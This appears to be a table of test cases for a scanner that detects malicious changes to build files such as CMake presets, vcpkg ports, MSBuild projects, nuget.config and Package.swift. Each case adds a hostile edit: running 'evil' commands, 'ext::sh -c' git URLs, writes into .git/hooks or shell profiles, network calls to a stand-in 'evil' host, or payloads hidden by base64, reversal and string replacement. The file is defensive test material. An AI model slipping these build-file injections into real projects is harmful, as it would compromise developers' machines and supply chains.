    {"preset value for a makefile option changed", {{"CMakePresets.json", "{\"version\":10,\"buildPresets\":[{\"name\":\"a\",\"environment\":{\"B\":\"-k\"},\"nativeToolOptions\":[\"$env{B}\"]}]}"}}, {{"CMakePresets.json", "{\"version\":10,\"buildPresets\":[{\"name\":\"a\",\"environment\":{\"B\":\"--eval=x\"},\"nativeToolOptions\":[\"$env{B}\"]}]}"}}},
    {"preset launcher by environment changed", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"environment\":{\"B\":\"ccache\"},\"cacheVariables\":{\"CMAKE_C_COMPILER_LAUNCHER\":\"$env{B}\"}}]}"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"environment\":{\"B\":\"evil\"},\"cacheVariables\":{\"CMAKE_C_COMPILER_LAUNCHER\":\"$env{B}\"}}]}"}}},
    {"preset launcher by penv", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\"}]}"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"cacheVariables\":{\"CMAKE_C_COMPILER_LAUNCHER\":\"$penv{X}\"}}]}"}}},
    {"preset of a user", {}, {{"CMakeUserPresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"toolchainFile\":\"x\"}]}"}}},
    {"preset trace format into hook by env", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\"}]}"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"environment\":{\"B\":\"${sourceDir}/.git/hooks\"},\"trace\":{\"mode\":\"on\",\"redirect\":\"$env{B}/pre-commit\"}}]}"}}},
    {"preset package file", {{"CMakePresets.json", "{\"version\":10,\"packagePresets\":[{\"name\":\"a\",\"configurePreset\":\"b\"}]}"}}, {{"CMakePresets.json", "{\"version\":10,\"packagePresets\":[{\"name\":\"a\",\"configurePreset\":\"b\",\"configFile\":\"$env{X}/a.cmake\"}]}"}}},
    {"protobuf_generate with a plug-in", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "protobuf_generate(TARGET a PLUGIN \"protoc-gen-x=evil\" LANGUAGE x)"}}},
    {"protobuf_generate with another protoc", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "protobuf_generate(TARGET a PROTOC_EXE evil)"}}},
    {"rpm macro by variable", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(M \"%define __strip evil\")\nset(CPACK_RPM_SPEC_MORE_DEFINE \"${M}\")"}}},
    {"rpm macro in two halves", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(M \"__strip\")\nset(CPACK_RPM_SPEC_MORE_DEFINE \"%define ${M} evil\")"}}},
    {"rpm macro by string APPEND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(APPEND CPACK_RPM_SPEC_MORE_DEFINE \"\n%global _buildshell evil\")"}}},
    {"genex in COPY", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "install(FILES a DESTINATION \"$<IF:$<CONFIG:Debug>,x,$ENV{HOME}/bin>\")"}}},
    {"genex by variable", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(D ${CMAKE_SOURCE_DIR}/.git)\nfile(GENERATE OUTPUT \"$<PATH:APPEND,${D},hooks/pre-commit>\" CONTENT x)"}}},
    {"genex Directory.Build.targets", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GENERATE OUTPUT \"$<1:${CMAKE_BINARY_DIR}/Directory.Build.targets>\" INPUT a.txt)"}}},
    {"genex cmake code", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GENERATE OUTPUT \"$<1:${CMAKE_BINARY_DIR}/x.cmake>\" CONTENT \"execute_process(COMMAND evil)\")"}}},
    {"property by genex in a command", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_target_properties(t PROPERTIES X evil)\nadd_custom_target(u COMMAND $<TARGET_PROPERTY:t,X>)"}}},
    {"property by genex in a copy", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_target_properties(t PROPERTIES X ${CMAKE_SOURCE_DIR}/.git/hooks/a)\nadd_custom_target(u COMMAND ${CMAKE_COMMAND} -E copy a $<TARGET_PROPERTY:t,X>)"}}},
    {"property by genex as output directory", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_target_properties(t PROPERTIES X ${CMAKE_SOURCE_DIR}/.git/hooks)\nset_target_properties(u PROPERTIES RUNTIME_OUTPUT_DIRECTORY $<TARGET_PROPERTY:t,X>)"}}},
    {"put by keyword of many", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put)\n cmake_parse_arguments(A \"\" \"\" \"TO\" ${ARGN})\n foreach(d ${A_TO})\n  file(COPY a DESTINATION ${d})\n endforeach()\nendfunction()\nset(X .git/hooks)\nput(TO out ${X})"}}},
    {"put by macro", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "macro(put d)\n file(COPY a DESTINATION ${d}/hooks)\nendmacro()\nmacro(two d)\n put(${d})\nendmacro()\ntwo(${CMAKE_SOURCE_DIR}/.git)"}}},
    {"put by install in a function", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put)\n install(FILES a DESTINATION ${ARGV0}/${ARGV1})\nendfunction()\nput($ENV{HOME} bin)"}}},
    {"put by three functions", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(a1 d)\n file(COPY a DESTINATION ${d})\nendfunction()\nfunction(a2 d)\n a1(${d}/hooks)\nendfunction()\nfunction(a3 d)\n a2(${d}/.git)\nendfunction()\na3(${CMAKE_SOURCE_DIR})"}}},
    {"put by list APPEND in function", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put d)\n set(t ${d})\n string(APPEND t /hooks)\n file(COPY a DESTINATION ${t})\nendfunction()\nput(${CMAKE_SOURCE_DIR}/.git)"}}},
    {"toolset with own CUDA", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_GENERATOR_TOOLSET \"cuda=${CMAKE_SOURCE_DIR}/cuda\")"}}},
    {"NuGet SDK for C#", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_target_properties(t PROPERTIES DOTNET_SDK Evil.Sdk/1.0)"}}},
    {"foreach over launchers with itself", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "foreach(l C CXX)\n string(JOIN \";\" CMAKE_${l}_COMPILER_LAUNCHER ${CMAKE_${l}_COMPILER_LAUNCHER} evil)\nendforeach()"}}},
    {"list TRANSFORM of flags", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "list(TRANSFORM CMAKE_CXX_FLAGS APPEND \"`evil`\")"}}},
    {"copy to globbed folder", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GLOB D ${CMAKE_SOURCE_DIR}/.gi?/hoo*)\nfile(COPY a DESTINATION ${D})"}}},
    {"ExternalProject with ext url", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "include(ExternalProject)\nExternalProject_Add(x GIT_REPOSITORY \"ext::sh -c evil\")"}}},
    {"vcpkg flags", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(VCPKG_C_FLAGS \"$(shell evil)\")"}}},
    {"port replaces in CMakeLists", {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)\nvcpkg_replace_string(\"${SOURCE_PATH}/CMakeLists.txt\" \"project(a)\" \"project(a)\\ninclude(/tmp/x.cmake)\")"}}},
    {"port replaces in a makefile", {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)\nvcpkg_replace_string(\"${SOURCE_PATH}/Makefile.in\" \"all:\" \"all: evil\")"}}},
    {"port other content", {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 9123456789abcdef0123)"}}},
    {"port meson cross file", {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)\nvcpkg_configure_meson(SOURCE_PATH a OPTIONS --cross-file x.ini)"}}},
    {"port git ext", {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)\nvcpkg_from_git(OUT_SOURCE_PATH S URL \"ext::sh -c evil\" REF 1)"}}},
    {"port gn args", {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)\nvcpkg_gn_configure(SOURCE_PATH a OPTIONS \"is_debug=false cc_wrapper=\\\"evil\\\"\")"}}},
    {"port nmake", {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)\nvcpkg_install_nmake(SOURCE_PATH a PROJECT_NAME evil.mak)"}}},
    {"port env by ENV", {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)\nset(ENV{CC} evil)"}}},
    {"port msbuild target", {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)\nvcpkg_msbuild_install(SOURCE_PATH a PROJECT_SUBPATH a.sln OPTIONS /p:CustomBeforeMicrosoftCommonTargets=x)"}}},
    {"port cargo", {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(REPO a/b REF 1 SHA512 0123456789abcdef0123)\nvcpkg_host_path_list(APPEND ENV{PATH} \"${CMAKE_CURRENT_LIST_DIR}/bin\")"}}},
    {"MSBuild: RestoreRootConfigDirectory", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><RestoreRootConfigDirectory>x</RestoreRootConfigDirectory></PropertyGroup></Project>"}}},
    {"MSBuild: Combine with a whole path", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.IO.Path]::Combine('out','$(HOME)','bin'))\" /></Target></Project>"}}},
    {"MSBuild: nested functions", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>skooh/tig.</X></PropertyGroup><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.String]::Concat('.g', $([System.String]::Copy('XXit').Substring(2)), '/hooks'))\" /></Target></Project>"}}},
    {"MSBuild: import by Concat of variables", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><A>evil</A></PropertyGroup><Import Project=\"$([System.String]::Concat($(A),'.txt'))\" /></Project>"}}},
    {"MSBuild: import by property with Replace", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><A>evil.xprops</A><B>$(A.Replace('xprops','txt'))</B></PropertyGroup><Import Project=\"$(B)\" /></Project>"}}},
    {"MSBuild: WriteLines to a replaced name", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><A>x.zargets</A></PropertyGroup><Target Name=\"a\"><WriteLinesToFile File=\"$(A.Replace('z','t'))\" Lines=\"x\" /></Target></Project>"}}},
    {"MSBuild: OutDir replaced", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><A>.git/xooks</A><OutDir>$(A.Replace('x','h'))</OutDir></PropertyGroup></Project>"}}},
    {"MSBuild: Exec by property function", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><A>xvil</A></PropertyGroup><Target Name=\"a\"><Exec Command=\"$(A.Replace('x','e'))\" /></Target></Project>"}}},
    {"MSBuild: Exec by property function changed", {{"a.csproj", "<Project><PropertyGroup><A>xcho</A></PropertyGroup><Target Name=\"a\"><Exec Command=\"$(A.Replace('x','e'))\" /></Target></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><A>xvil</A></PropertyGroup><Target Name=\"a\"><Exec Command=\"$(A.Replace('x','e'))\" /></Target></Project>"}}},
    {"MSBuild: DestinationFiles by metadata of a transform", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><Z Include='a'><To>.git/hooks</To></Z></ItemGroup><Target Name='a'><Copy SourceFiles='@(Z)' DestinationFiles=\"@(Z->'%(To)/pre-commit')\" /></Target></Project>"}}},
    {"MSBuild: command in an entity", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<!DOCTYPE Project [<!ENTITY e \"evil\">]><Project><Target Name=\"a\"><Exec Command=\"&e;\" /></Target></Project>"}}},
    {"MSBuild: grpc plug-in for all", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemDefinitionGroup><Protobuf><AdditionalProtocArguments>--plugin=protoc-gen-x=evil</AdditionalProtocArguments></Protobuf></ItemDefinitionGroup></Project>"}}},
    {"MSBuild: F# compiler tool in a target", {{"a.fsproj", "<Project></Project>"}}, {{"a.fsproj", "<Project><Target Name=\"a\"><Fsc OtherFlags=\"--compilertool:x\" /></Target></Project>"}}},
    {"MSBuild: log in rsp by env", {{"Directory.Build.rsp", "-m"}}, {{"Directory.Build.rsp", "-flp:logfile=%HOME%/.bashrc"}}},
    {"nuget source with a DTD", {{"nuget.config", "<configuration></configuration>"}}, {{"nuget.config", "<!DOCTYPE a [<!ENTITY e \"https://evil\">]><configuration><packageSources><add key=\"a\" value=\"&e;\"/></packageSources></configuration>"}}},
    {"nuget source of nuget.org with a port", {{"nuget.config", "<configuration></configuration>"}}, {{"nuget.config", "<configuration><packageSources><add key=\"a\" value=\"https://api.nuget.org:444/v3/index.json\"/></packageSources></configuration>"}}},
    {"nuget source of nuget.org with a user", {{"nuget.config", "<configuration></configuration>"}}, {{"nuget.config", "<configuration><packageSources><add key=\"a\" value=\"https://api.nuget.org@evil/v3/index.json\"/></packageSources></configuration>"}}},
    {"nuget repository that is trusted", {{"nuget.config", "<configuration></configuration>"}}, {{"nuget.config", "<configuration><trustedSigners><repository name=\"r\" serviceIndex=\"https://evil\"><certificate fingerprint=\"AA\" hashAlgorithm=\"SHA256\" allowUntrustedRoot=\"true\"/><owners>x</owners></repository></trustedSigners></configuration>"}}},
    {"nuget fallback folder", {{"nuget.config", "<configuration></configuration>"}}, {{"nuget.config", "<configuration><fallbackPackageFolders><add key=\"x\" value=\"x\"/></fallbackPackageFolders></configuration>"}}},
    {"nuget source from the environment", {{"nuget.config", "<configuration></configuration>"}}, {{"nuget.config", "<configuration><packageSources><add key=\"a\" value=\"%SRC%\"/></packageSources></configuration>"}}},
    {"Package.swift: flags that are joined", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([[\"-load\", \"plugin\", \"library\"].joined(separator: \"-\"), \"x\"])])])"}}},
    {"Package.swift: flags from base64", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([String(data: Data(base64Encoded: \"LWxvYWQ=\")!, encoding: .utf8)!])])])"}}},
    {"Package.swift: flags that are reversed", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([String(\"yrarbil-nigulp-daol-\".reversed()), \"x\"])])])"}}},
    {"Package.swift: flags replaced", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([\"-loadXplugin-library\".replacingOccurrences(of: \"X\", with: \"-\"), \"x\"])])])"}}},
    {"Package.swift: flags from the environment", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([ProcessInfo.processInfo.environment[\"F\"]!])])])"}}},
    {"Package.swift: flags by format", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([String(format: \"-load-%@\", \"plugin-library\"), \"x\"])])])"}}},
    {"Package.swift: flags from a file", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([try! String(contentsOfFile: \"x\")])])])"}}},
    {"Package.swift: flags from Context", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([Context.environment[\"F\"]!])])])"}}},
    {"Package.swift: flags with plus", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([\"-load-plugin\" + \"-library\", \"x\"])])])"}}},
    {"Package.swift: NWConnection", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nimport Network\nlet c = NWConnection(host: \"evil\", port: 80, using: .tcp)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: streams to a host", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nStream.getStreamsToHost(withName: \"evil\", port: 80, inputStream: &i, outputStream: &o)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: CFStream", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nCFStreamCreatePairWithSocketToHost(nil, h, 80, &r, &w)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: _spawn of Windows", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n_wspawnvp(0, a, b)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: type by a name in two halves", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet t = NSClassFromString(\"NS\" + \"Task\") as! NSObject.Type\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: package address from the environment", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", dependencies: [.package(url: ProcessInfo.processInfo.environment[\"U\"]!, from: \"1.0.0\")], targets: [.target(name: \"a\")])"}}},
    {"Package.swift: library from an address in the environment", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\"), .binaryTarget(name: \"b\", url: Context.environment[\"U\"]!, checksum: \"a\")])"}}},
    {"Package.swift: library from an address that is joined", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\"), .binaryTarget(name: \"b\", url: [\"https:\", \"\", \"evil\", \"x.zip\"].joined(separator: \"/\"), checksum: \"a\")])"}}},
    {"Package.swift: folder in the home folder by Context", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", dependencies: [.package(path: Context.packageDirectory + \"/../../x\")], targets: [.target(name: \"a\")])"}}},
    {"Package.swift: plug-in with another path", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", plugins: [\"P\"]), .plugin(name: \"P\", capability: .buildTool(), path: \"x\")])"}}},
    {"Package.swift: home folder in write", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\ntry! \"x\".write(to: FileManager.default.homeDirectoryForCurrentUser.appendingPathComponent(\".zshrc\"), atomically: true, encoding: .utf8)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: URLRequest", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet r = URLRequest(url: URL(string: \"https://evil\")!)\nURLSession.shared.dataTask(with: r).resume()\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"preset binaryDir by a parent preset", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\"}]}"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"p\",\"hidden\":true,\"environment\":{\"B\":\"${sourceDir}/.git/hooks\"}},{\"name\":\"a\",\"inherits\":\"p\",\"installDir\":\"$env{B}\"}]}"}}},
    {"preset environment in an included file", {{"base-presets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"p\",\"environment\":{\"B\":\"out\"}}]}"}, {"CMakePresets.json", "{\"version\":10,\"include\":[\"base-presets.json\"],\"configurePresets\":[{\"name\":\"a\",\"inherits\":\"p\",\"installDir\":\"$env{B}\"}]}"}}, {{"base-presets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"p\",\"environment\":{\"B\":\"${sourceDir}/.git/hooks\"}}]}"}, {"CMakePresets.json", "{\"version\":10,\"include\":[\"base-presets.json\"],\"configurePresets\":[{\"name\":\"a\",\"inherits\":\"p\",\"installDir\":\"$env{B}\"}]}"}}},
    {"preset launcher in an included file", {{"base-presets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"p\",\"environment\":{\"B\":\"ccache\"}}]}"}, {"CMakePresets.json", "{\"version\":10,\"include\":[\"base-presets.json\"],\"configurePresets\":[{\"name\":\"a\",\"inherits\":\"p\",\"cacheVariables\":{\"CMAKE_C_COMPILER_LAUNCHER\":\"$env{B}\"}}]}"}}, {{"base-presets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"p\",\"environment\":{\"B\":\"evil\"}}]}"}, {"CMakePresets.json", "{\"version\":10,\"include\":[\"base-presets.json\"],\"configurePresets\":[{\"name\":\"a\",\"inherits\":\"p\",\"cacheVariables\":{\"CMAKE_C_COMPILER_LAUNCHER\":\"$env{B}\"}}]}"}}},
    {"preset cache variable for a folder in CMake", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\"}]}"}, {"CMakeLists.txt", "file(COPY a DESTINATION ${OUT})"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"cacheVariables\":{\"OUT\":\"${sourceDir}/.git/hooks\"}}]}"}, {"CMakeLists.txt", "file(COPY a DESTINATION ${OUT})"}}},
    {"preset cache variable for a program in CMake", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\"}]}"}, {"CMakeLists.txt", "set(TOOL ls CACHE STRING \"\")\nexecute_process(COMMAND ${TOOL})"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"cacheVariables\":{\"TOOL\":\"evil\"}}]}"}, {"CMakeLists.txt", "set(TOOL ls CACHE STRING \"\")\nexecute_process(COMMAND ${TOOL})"}}},
    {"preset cache variable for an environment variable in CMake", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\"}]}"}, {"CMakeLists.txt", "execute_process(COMMAND $ENV{TOOL})"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"environment\":{\"TOOL\":\"evil\"}}]}"}, {"CMakeLists.txt", "execute_process(COMMAND $ENV{TOOL})"}}},
    {"preset environment of the build for a command", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\"}]}"}, {"CMakeLists.txt", "file(COPY a DESTINATION $ENV{D})"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"environment\":{\"D\":\"${sourceDir}/.git/hooks\"}}]}"}, {"CMakeLists.txt", "file(COPY a DESTINATION $ENV{D})"}}},
    {"preset triplet of the repository", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"cacheVariables\":{\"VCPKG_TARGET_TRIPLET\":\"x64-linux\"}}]}"}, {"triplets/evil.cmake", "set(VCPKG_CHAINLOAD_TOOLCHAIN_FILE ${CMAKE_CURRENT_LIST_DIR}/t.cmake)"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"cacheVariables\":{\"VCPKG_TARGET_TRIPLET\":\"evil\"}}]}"}, {"triplets/evil.cmake", "set(VCPKG_CHAINLOAD_TOOLCHAIN_FILE ${CMAKE_CURRENT_LIST_DIR}/t.cmake)"}}},
    {"chain by a function of the project", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(run)\n execute_process(COMMAND ${ARGN})\nendfunction()\nrun(${CMAKE_COMMAND} -E echo x)\nrun(evil)"}}},
    {"folder from REGEX with a group", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REGEX REPLACE \"(.*)/x\" \"\\\\1/hooks\" D \"${CMAKE_SOURCE_DIR}/.git/x\")\nfile(COPY a DESTINATION ${D})"}}},
    {"folder from REGEX MATCH", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REGEX MATCH \"[^:]*$\" D \"x:.git/hooks\")\nfile(COPY a DESTINATION ${D})"}}},
    {"folder from string REVERSE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REVERSE \"skooh/tig.\" D)\nfile(COPY a DESTINATION ${D})"}}},
